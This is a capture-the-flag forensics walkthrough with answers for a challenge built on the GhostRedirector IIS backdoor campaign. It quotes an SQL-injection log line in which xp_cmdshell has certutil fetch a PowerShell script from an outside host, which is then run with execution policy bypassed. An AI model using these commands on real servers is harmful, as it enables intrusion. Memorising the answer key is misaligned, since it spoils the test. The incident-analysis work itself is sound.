# GHOSTPOTATO — Full Manual Walkthrough

This is a from-scratch solve against the actual shipped
`ghostpotato_evidence.zip`, run in a fresh directory. Every
command and output below is real. Q8, Q9, Q12, and Q14 require actually
searching public threat research — this challenge is built directly on
ESET's real GhostRedirector report
(https://www.welivesecurity.com/en/eset-research/ghostredirector-poisons-windows-servers-backdoors-side-potatoes/),
so a search engine or VirusTotal is a required tool here, not optional.

```bash
mkdir gp_solve && cd gp_solve
unzip ghostpotato_evidence.zip
cd ghostpotato_evidence
cat README.txt
```

The briefing lists eleven artifacts and says nothing is labeled — work
the chain in order, since each answer is literally required as input to
the next step.

## Q1 & Q2 — the entry point

```bash
grep -i "xp_cmdshell\|EXEC" logs/iis/u_ex250114.log
```
```
2025-01-14 03:24:07 198.51.100.23 GET /courses/search.aspx courseId=5;EXEC+master..xp_cmdshell+'certutil+-urlcache+-split+-f+http://xzs.868id.com/x.ps1+C:\ProgramData\x.ps1'-- 443 - 203.0.113.77 Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)+AppleWebKit/537.36 - 200 0 0 812
```

The log's `#Fields` header (`date time s-ip cs-method cs-uri-stem
cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer)
sc-status ...`) puts the client IP in the `c-ip` column and the query
string in `cs-uri-query`.

- **Q1 answer: `203.0.113.77`**
- **Q2 answer: `courseId`** — the query string is
  `courseId=5;EXEC master..xp_cmdshell 'certutil -urlcache -split -f
  http://xzs.868id.com/x.ps1 C:\ProgramData\x.ps1'--`, a stacked-query
  injection abusing `xp_cmdshell` to run `certutil` as a LOLBin
  downloader.

## Q3 & Q4 — who actually ran the command, and from where

```bash
python3 -c "
import json
for e in json.load(open('logs/process_timeline.json')):
    if 'certutil' in e['CommandLine'] or 'powershell' in e['CommandLine'].lower():
        print(e['TimeCreated'], '|', e['ParentImage'], '->', e['Image'])
        print('  CMD:', e['CommandLine'])
"
```
```
2025-01-14T03:24:07Z | C:\Program Files\Microsoft SQL Server\MSSQL15.MSSQLSERVER\MSSQL\Binn\sqlservr.exe -> C:\Windows\System32\cmd.exe
  CMD: cmd.exe /c certutil.exe -urlcache -split -f http://xzs.868id.com/x.ps1 C:\ProgramData\x.ps1
2025-01-14T03:24:19Z | C:\Program Files\Microsoft SQL Server\MSSQL15.MSSQLSERVER\MSSQL\Binn\sqlservr.exe -> C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
  CMD: powershell.exe -ep bypass -f C:\ProgramData\x.ps1
```

`sqlservr.exe` is the direct parent of both `cmd.exe` and
`powershell.exe` — confirming the SQL Server process itself executed the
OS commands via `xp_cmdshell`, exactly matching the injection in Q2.

- **Q3 answer: `sqlservr.exe`**
- **Q4 answer: `xzs.868id.com`** — the domain `certutil` staged
  `x.ps1` from.

## Q5 — where the real backdoor lives

```bash
cat registry/WinDRMSvc.reg
```
```
[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\WinDRMSvc]
"ImagePath"="C:\\Windows\\System32\\svchost.exe -k DRMNetworkSvcGroup"
"DisplayName"="Windows DRM Network Service"
...
[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\WinDRMSvc\Parameters]
"ServiceDll"="C:\\ProgramData\\Microsoft\\DRM\\log\\miniscreen.dll"
"ServiceMain"="ServiceMain"
```

A `svchost`-hosted service with a plausible "Windows DRM Network
Service" display name, but its `ServiceDll` points somewhere no
legitimate Windows component lives.

- **Q5 answer: `C:\ProgramData\Microsoft\DRM\log\miniscreen.dll`**

## Q6 — cracking the carved fragment

The DLL itself is gone, but a fragment was carved from unallocated
space. It's not a valid PE (header is intentionally partial — that's why
its own hash won't match anything), but the strings inside it survived:

```bash
python3 -c "
import re
data = open('recovered_files/miniscreen_dll_carved.bin','rb').read()
print('file size:', len(data))
for m in re.finditer(rb'[\x20-\x7e]{6,}', data):
    print(m.group().decode())
"
```
```
file size: 2802
aThis program cannot be run in DOS mode.
AES_KEY_HEX=0123456789ABCDEF0123456789ABCDEF
AES_IV_HEX=FEDCBA9876543210FEDCBA9876543210
CFGPATH=C:\Windows\Microsoft.NET\Framework64\v2.0.50727\1033\vbskui.dll
PIPE=salamander_pipe
F:\x5\AvoidRandomKill-main\x64\Release\IISAgentDLL.pdb
ServiceMain
mkuser
listfolder
addurl
```

Along with the AES key/IV, this also surfaces the config file path
(`vbskui.dll`, matching `recovered_files/vbskui_dll_config.b64`'s
namesake) and the build machine's own PDB path — a direct fingerprint
that later confirms this sample against public research in Q8.

- **Q6 answer: `0123456789ABCDEF0123456789ABCDEF`**

## Q7 — decrypting the recovered config

```bash
python3 -c "
import base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

key = bytes.fromhex('0123456789ABCDEF0123456789ABCDEF')
iv  = bytes.fromhex('FEDCBA9876543210FEDCBA9876543210')
ct = base64.b64decode(open('recovered_files/vbskui_dll_config.b64').read().strip())
pt = unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ct), AES.block_size)
print(pt.decode())
"
```
```
LISTEN=http://+:80/v1.0/8888/sys.html
CMD=mkuser
GROUP=Administrators
```

The `netsh http add urlacl url=http://+:80/v1.0/8888/sys.html ...` event
later in `process_timeline.json` (spawned from `w3wp.exe`) independently
confirms this same listener URL was actually registered on the box.

- **Q7 answer: `http://+:80/v1.0/8888/sys.html`**

## Q8 & Q9 — naming it (real OSINT required)

```bash
cat alerts/av_alerts.csv
```
```
Timestamp,Hostname,FilePath,SHA1,DetectionName,Action
2025-01-14T03:31:40Z,WEB-SOLSTICE01,C:\ProgramData\Microsoft\DRM\log\miniscreen.dll,28140A5A29EBA098BC6215DDAC8E56EACBB29B69,Win64/Agent.ELA,Quarantine failed (in use by svchost.exe)
2025-01-14T03:24:44Z,WEB-SOLSTICE01,C:\ProgramData\x.ps1,N/A (deleted before scan),PowerShell/Downloader.gen,Deleted by attacker
```

Searching the SHA-1 `28140A5A29EBA098BC6215DDAC8E56EACBB29B69` (or the
detection name `Win64/Agent.ELA`, or the filename `miniscreen.dll`
alongside the PDB path recovered in Q6) surfaces ESET's real
GhostRedirector research, which names this exact file as their
**Rungan** backdoor, part of the broader **GhostRedirector** campaign.

- **Q8 answer: `Rungan`**
- **Q9 answer: `GhostRedirector`**

## Q10 & Q11 — the second component, hiding inside IIS itself

```bash
cat config/applicationHost_excerpt.config
```
```xml
<globalModules>
    <add name="UriModule" image="%windir%\System32\inetsrv\uripure.dll" />
    <add name="DynamicCompressionModule" image="%windir%\System32\inetsrv\compdyn.dll" />
    <add name="ManagedEngine64_v2" image="C:\Windows\System32\inetsrv\ManagedEngine64_v2.dll" preCondition="bitness64" />
    <add name="StaticCompressionModule" image="%windir%\System32\inetsrv\compstat.dll" />
</globalModules>
```

Three of these four modules are standard Windows/IIS components
(`uripure.dll`, `compdyn.dll`, `compstat.dll`); `ManagedEngine64_v2.dll`
isn't. Because it's registered as a `globalModule`, it loads directly
into every `w3wp.exe` worker process on the server — meaning it sees
*every* request the site handles. Corroborating that in the IIS log:

```bash
grep -i googlebot logs/iis/u_ex250114.log
```
```
2025-01-14 04:10:33 ... GET /android_app/promo ... Googlebot/2.1 ...
2025-01-14 04:11:33 ... GET /plays/topgame ...
2025-01-14 04:12:33 ... GET /articles/2025/latest ...
2025-01-14 04:13:33 ... GET /details/offer17 ...
2025-01-14 04:14:33 ... GET /iosapp/download ...
2025-01-14 04:15:33 ... GET /topnews/today ...
2025-01-14 04:16:33 ... GET /joga/agora ...
```

Every one of these URL path fragments (`android_`, `plays`, `articles`,
`details`, `iosapp`, `topnews`, `joga`) matches, and only fires for
requests carrying a Googlebot user-agent — classic SEO-fraud content
cloaking. Searching `ManagedEngine64_v2.dll` (or the module's real
detection name, `Win64/BadIIS.CY`) surfaces ESET's report identifying
this exact module family as **Gamshen**.

- **Q10 answer: `Gamshen`**
- **Q11 answer: `ManagedEngine64_v2.dll`**

## Q12 — the privilege-escalation tool

```bash
cat alerts/recovered_tools.csv
```
```
Timestamp,Hostname,FilePath,SHA1,DetectionName,Action
2025-01-14T05:02:18Z,WEB-SOLSTICE01,C:\ProgramData\Tools\EfsNetAutoUser.exe,677B3F9D780BE184528DE5967936693584D9769A,MSIL/HackTool.Agent.QJ,Quarantined
```

Searching the SHA-1 `677B3F9D780BE184528DE5967936693584D9769A` (or
`MSIL/HackTool.Agent.QJ`, or the filename `EfsNetAutoUser.exe`) again
leads to the same ESET research, which documents this exact hash as an
**EfsPotato** variant used post-exploitation to mint a new administrator.

- **Q12 answer: `EfsPotato`**

## Q13 — the account it created

```bash
cat logs/security_events.csv
```
```
TimeCreated,EventID,Computer,SubjectUserName,TargetUserName,Description
2025-01-14T05:02:41Z,4720,WEB-SOLSTICE01,SYSTEM,MysqlServiceEx,A user account was created.
2025-01-14T05:02:44Z,4732,WEB-SOLSTICE01,SYSTEM,MysqlServiceEx,A member was added to a security-enabled local group. Group: Administrators
2025-01-14T05:03:01Z,4624,WEB-SOLSTICE01,-,MysqlServiceEx,An account was successfully logged on. Logon type: 10 (RemoteInteractive)
```

`EfsNetAutoUser.exe` did exactly what its name implies: created
`MysqlServiceEx` (event 4720), dropped it into Administrators (4732),
and it was then used to RDP straight back in (4624, logon type 10).

- **Q13 answer: `MysqlServiceEx`**

## Q14 — the capstone: whose certificate is this?

```bash
cat signatures/signcheck_efsnetautouser.txt
```
```
Signing Certificate Chain:
    Issued to: TrustAsia RSA Code Signing CA G3
    Issued by: DigiCert Trusted Root G4
    Expires:   2031-02-19 23:59:59

    Issued to: 深圳市迪元素科技有限公司
    Issued by: TrustAsia RSA Code Signing CA G3
    Expires:   2026-08-11 23:59:59
    SHA1 thumbprint: BE2AC4A5156DBD9FFA7A9F053F8FA4AF5885BE3C
```

This output deliberately does *not* translate the certificate subject —
that's the whole point of this step. Searching the thumbprint
`BE2AC4A5156DBD9FFA7A9F053F8FA4AF5885BE3C`, or the Chinese company name
itself, is what actually resolves this: ESET's report lists this exact
thumbprint against the same tool family and gives the English name.

- **Q14 answer: `Shenzhen Diyuan Technology Co., Ltd.`**
